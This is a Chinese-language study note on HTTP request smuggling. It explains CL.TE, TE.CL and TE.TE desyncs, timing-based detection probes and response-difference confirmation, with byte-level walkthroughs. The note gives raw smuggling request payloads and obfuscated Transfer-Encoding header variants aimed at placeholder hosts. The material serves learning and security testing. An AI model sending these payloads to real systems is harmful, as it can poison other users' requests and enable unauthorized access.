
# HTTP 走私

**HTTP 走私的本质是：前端和后端各自有一个“读到哪儿为止”的游标。只要让这两个游标错位，多出来的那段字节就会变成下一个请求的开头。**

> 所谓 HTTP 请求走私攻击，顾名思义，就会像走私一样在一个 HTTP 请求包中夹带另一个或多个 HTTP 请求包，在前端看来是一个 HTTP 请求包，但是到了后端可能会被解析器分解开从而导致夹带的 HTTP 请求包也会被解析，最终可以导致未授权访问敏感数据或攻击其他用户。

[高级漏洞篇之HTTP请求走私专题 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/375462.html)

大多数 HTTP 请求走私漏洞的出现是因为 HTTP 规范提供了两种不同的方法指定请求的结束位置

- Content-Length 头 
	    
- Transfer-Encoding 头


 `Content-Length` ：直接给字节数。

 `Transfer-Encoding: chunked` ：分块，每块前面写十六进制的长度，读到“长度为 0 的块”就算结束
 
Content-Length 头以字节为单位指定消息正文的长度
```
POST /search HTTP/1.1 
Host: normal-website.com 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 11 

q=smuggling
```

Transfer-Encoding 头一般指定邮件正文使用分块编码
```
POST /search HTTP/1.1 
Host: normal-website.com 
Content-Type: application/x-www-form-urlencoded 
Transfer-Encoding: chunked 
b 
q=smuggling 
0
```

直到块大小为 0 字节时视为正文的结束
> HTTP 规范中规定，如果两个头同时存在则忽略 Content-Length 头

此时如果出现一下两种情况：

- 一些服务器不支持 Transfer-Encoding 头
    
- 如果对头做了混淆处理则有些服务器虽然支持 Transfer-Encoding 头也不会处理它


## **HTTP 请求走私攻击大致分为三种，CL.TE、TE.CL、TE.TE**
### CL.TE

首先请求包中需要同时包含 CL 头(Content-Length)和 TE 头(Transfer-Encoding)

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

> 从上面这一个 HTTP 请求包来看，CL 头设置的是 13，即从正文开始算包含 13 个字节的内容为止算是一个请求包，但是当这个请求包发到后端服务器时会采用 TE 头来处理请求包，此时会因为 0 的下一行是空行而认为该请求包已经结束了，那么多出来的内容怎么办呢？
> **会被认为是下一个请求包的开始，此时则会产生 HTTP 请求走私攻击**

`0\r\n\r\n` 是 5 字节，`SMUGGLED` 是 8 字节，加起来 13，对上了
CL 设置的是 13，这一整段都是正文，但后端 TE 读到 `0\r\n\r\n` 就结束了, `SMUGGLED` 留在缓冲区，变成下一个请求的开头


### TE.CL
前端服务器使用 TE 头处理，而后端服务器使用 CL 头处理


```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0
```

> 原理就是前端服务器通过使用 TE 头指定的分块编码来分割处理请求包，既然是分块编码，就得指定每个分块的大小，就如上述代码所示，第一个分块大小为 8 字节长，第二个分块大小为 0，分块编码会一直读取直到分块大小为 0，所以以上的请求包会被前端当成一个请求包转发到后端服务器，但是到了后端服务器会因为 CL 头指定的长度仅包括了 8 及后面的 CLRF 字符而将这个请求包分割成两个处理，这就导致了 HTTP 请求走私漏洞

**前端：** 认 TE → 读到 `0` 块，认为整段是一个请求，全部转发
**后端：** 认 CL=3 → 只消费 `8\r\n` 三个字节，剩下的 `SMUGGLED\r\n0\r\n\r\n` 变成下一个请求的开头

### TE.TE


前后端**都支持** TE，但用某种写法让其中一边**认不出来**，于是它退回用 CL

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
Transfer-Encoding
: chunked
```
原理：一边把这种写法当无效值忽略了 → 它按 CL 解析；另一边认了 → 按 TE 解析。两边又错位了


## 寻找 http 走私攻击
## 计时法
### `CL.TE `
> 当同时存在 CL 头和 TE 头时，如果请求包正文的长度大于 CL 头指定的长度，则会导致请求包只有 CL 头指定长度内的内容，从而导致后端服务器因为采用 TE 头处理而一直等待后续请求包，最终会导致超时

```
POST / HTTP/1.1
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```
前端按 CL 只转发 4 字节（`1\r\nA`），后端按 TE 发现第一块数据后面缺 CRLF，**会一直等**,
超时就说明是 CL.TE

空行之后的正文一共 **7 个字节**：

```
1 \r \n A \r \n X
```
**第一步：前端按 CL=4 处理。**

它只切前 4 个字节：


```
1\r\nA
```

把这 4 个字节转给后端。剩下的 `\r\nX` 留在前端自己的缓冲区里，没人动

**第二步：后端按 TE 处理这 4 个字节**


```
读长度行 "1\r\n"     → 大小 = 1
读 1 个字节数据       → "A"
读块尾的 \r\n         → ← 这里没有字节了
```

**后端卡在“等块尾那两个字节”上，永远等不到。**

它不回响应 → 前端也一直等 → 你这边就是**请求挂住/超时**


### `TE.CL`

```
POST / HTTP/1.1
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

> 如果正文是被空行分隔的两部分则也会导致仅发出不完整的请求导致后端服务器在利用 CL 头接收请求包时等待，直到超时

前端按 TE 认为正文结束、全部转发；后端按 CL=6 只读到 5 字节（`0\r\n\r\nX`）→ 等第 6 个字节

空行之后的正文是 **5 个字节**：`0\r\n\r\nX`。

**第一步：前端按 TE 处理。**

```
读长度行 "0\r\n"   → 大小 = 0 → 正文结束
再读 trailer 空行  → "\r\n" → 完
```

前端认为正文就这 5 个字节，转发给后端。那个 `X` 它没消费，留给自己当“下一个请求的开头”

**第二步：后端按 CL=6 处理。**

```
需要 6 个字节的正文
实际只收到 5 个
```

**后端差 1 个字节，卡住等。** 同样挂住。

**判读：探针二挂住 → 后端在用 CL，而前端按 TE 只给了 5 个字节 → TE.CL。**

> [!warning]
> 值得注意的是如果应用程序可能受到 CL.TE 攻击，那么针对 TE.CL 漏洞的利用计时技术的测试可能会干扰其他应用程序用户。因此，要保持隐蔽并最大程度地减少超时现象，应该首先使用 CL.TE 测试，只有在第一次测试不成功时才继续进行 TE.CL 测试

也就是说会污染
> 探针也可能被**前端自己**卡住：比如探针一发到一个两端都用 TE 的站点上，前端按 TE 解析 `1\r\nA\r\nX`，读完 `A` 之后要读下一个块的长度行，`X` 后面缺 `\r\n`，前端就会等客户端继续发。
> 
> **你看到的同样是挂住，但等的人不一样。**
> 
> 所以单靠超时，只能得出“有一端在等”，未必能定死是哪一种。黑盒里想确认，更可靠的是第二个方法——因为它能直接看到“残留字节变成了请求”，那是实锤



## 利用响应差异确认
发送两次请求，第一个是魔改的请求包，第二个是正常的请求，这样就能用第一个请求干扰后端服务器对第二个请求包的处理
### `CL.TE`
因为是 CL.TE，所以在第一个请求包结束以后加入一个空行再开始编写第二个请求包，像这样
```
POST /search ...
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: x
```
按 CL=49，把上面这些**全部**当成正文，原样转给后端
正文到这里就完了。**剩下的 `GET /404 HTTP/1.1\r\nFoo: x` 留在后端缓冲区**


> 第一次发送这个请求包会因为后端服务器利用 TE 头处理而将第二个请求包作为单独的请求包处理，但是第二个请求包又不完整，所以会等待后续的请求包，当第二次发送请求后会将上一次的剩余的请求头与这一次请求包合并起来处理，此时会接收到异常的响应，就能判断存在 CL.TE 漏洞，像这样
> 第二个请求是正常的 `POST /search`。后端把它接在那半截后面：
```
GET /404 HTTP/1.1 
Foo: xPOST /search HTTP/1.1 
Host: vulnerable-website.com 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 11 

q=smuggling
```


### `TE.CL`

```
POST /search HTTP/1.1 
Host: vulnerable-website.com 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 4 
Transfer-Encoding: chunked 

7c 
GET /404 HTTP/1.1 
Host: vulnerable-website.com 
Content-Type: application/x-www-form-urlencoded 
Content-Length: 144 

x= 
0
```

用文章那个 payload 走一遍。先验算 `7c`：十六进制 124，那 124 字节正好是
```
GET /404 HTTP/1.1\r\n                                19
Host: vulnerable-website.com\r\n                     30
Content-Type: application/x-www-form-urlencoded\r\n  48
Content-Length: 144\r\n                              21
\r\n                                                  2
x=\r\n                                                4
                                                    ───
                                                    124 ✓
```

```
读到 "7c\r\n"   → 块大小 = 124
读 124 字节数据 → 就是上面那一整段
读 "\r\n"       → 块尾
读到 "0\r\n"    → 正文结束
```


```
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
```

注意它自带 `Content-Length: 144` —— 这是故意写的，比它自己的正文（`x=` 才 2 字节）大得多

你发的是正常的 `POST /search`。后端正在等 `GET /404` 那 144 字节的正文，**你第二个请求的字节正好被当成它的正文**

于是后端处理的是： `GET /404` ，而且它「读完」了。


```
第 1 个请求  →  收到它自己的响应
第 2 个请求  →  收到 404（本应是搜索页）
```

**实锤：我发的是搜索，回的是 404**